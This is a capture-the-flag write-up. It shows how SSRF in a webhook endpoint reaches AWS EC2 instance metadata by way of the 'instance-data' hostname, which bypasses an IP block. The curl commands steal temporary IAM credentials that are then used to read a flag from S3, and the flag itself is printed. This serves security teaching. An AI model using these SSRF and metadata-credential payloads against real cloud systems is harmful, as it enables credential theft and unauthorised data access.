# The Cloud – Writeup

**Category:** Cloud Security / AWS / SSRF
**Difficulty:** Hard

---

## Challenge Overview

The challenge exposes a monitoring dashboard at:

```text
http://13.233.174.245/
```

The homepage lists several debug endpoints:

```text
/status
/metrics/system
/metrics/config
/metrics/endpoints
/internal/webhook
```

Among these, `/metrics/config` leaks valuable cloud configuration information.

```json
{
  "identity": {
    "imds": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "provider": "ec2-instance-metadata"
  },
  "storage": {
    "backend": "s3",
    "bucket": "fam-ctf-cloud-challenge",
    "prefix": "players/2628",
    "region": "ap-south-1"
  }
}
```

From this, the target storage location is identified as:

```text
s3://fam-ctf-cloud-challenge/players/2628/
```

---

## Discovering the SSRF Endpoint

The application exposes an internal webhook endpoint.

```bash
curl 'http://13.233.174.245/internal/webhook'
```

Response:

```json
{
  "error": "Missing 'url' parameter",
  "usage": "POST /internal/webhook?url=<target>",
  "note": "Only internal AWS endpoints are permitted (169.254.x.x, *.amazonaws.com)"
}
```

This indicates that the endpoint can be abused as an **SSRF (Server-Side Request Forgery)** primitive to access internal AWS resources.

---

## Accessing the Instance Metadata Service

Direct requests to the EC2 metadata IP (`169.254.169.254`) are blocked.

The challenge hint states:

> "The instance knows who it is."

This suggests using the alternative hostname:

```text
http://instance-data/
```

which resolves to the EC2 Instance Metadata Service (IMDS).

---

## Step 1 – Obtain an IMDSv2 Token

Request an IMDSv2 session token through the SSRF endpoint.

```bash
curl -X PUT \
'http://13.233.174.245/internal/webhook?url=http://instance-data/latest/api/token' \
-H 'X-aws-ec2-metadata-token-ttl-seconds: 21600'
```

Save the returned IMDS token.

---

## Step 2 – Retrieve the IAM Role

Using the IMDS token, query the attached IAM role.

```bash
curl \
'http://13.233.174.245/internal/webhook?url=http://instance-data/latest/meta-data/iam/security-credentials/' \
-H 'X-aws-ec2-metadata-token: <IMDS_TOKEN>'
```

The response reveals the instance role:

```text
ctf-cloud-player-2628
```

---

## Step 3 – Obtain Temporary AWS Credentials

Retrieve the temporary credentials assigned to the instance role.

```bash
curl \
'http://13.233.174.245/internal/webhook?url=http://instance-data/latest/meta-data/iam/security-credentials/ctf-cloud-player-2628' \
-H 'X-aws-ec2-metadata-token: <IMDS_TOKEN>'
```

The response includes:

* AccessKeyId
* SecretAccessKey
* Session Token

These credentials can now be used to authenticate requests to AWS services.

---

## Step 4 – Enumerate the S3 Bucket

Using the temporary credentials, sign S3 requests for the following bucket:

```text
Bucket : fam-ctf-cloud-challenge
Region : ap-south-1
Prefix : players/2628/
```

Listing the specified prefix reveals:

```xml
<Key>players/2628/flag.txt</Key>
```

---

## Step 5 – Retrieve the Flag

Generate a pre-signed GET request for:

```text
https://fam-ctf-cloud-challenge.s3.ap-south-1.amazonaws.com/players/2628/flag.txt
```

Finally, fetch the object through the webhook so the request originates from the trusted EC2 environment.

The retrieved file contains the flag.

---

# Flag

```text
FAM{cl0ud_ssrf_imds_1424fc97e7d3}
```
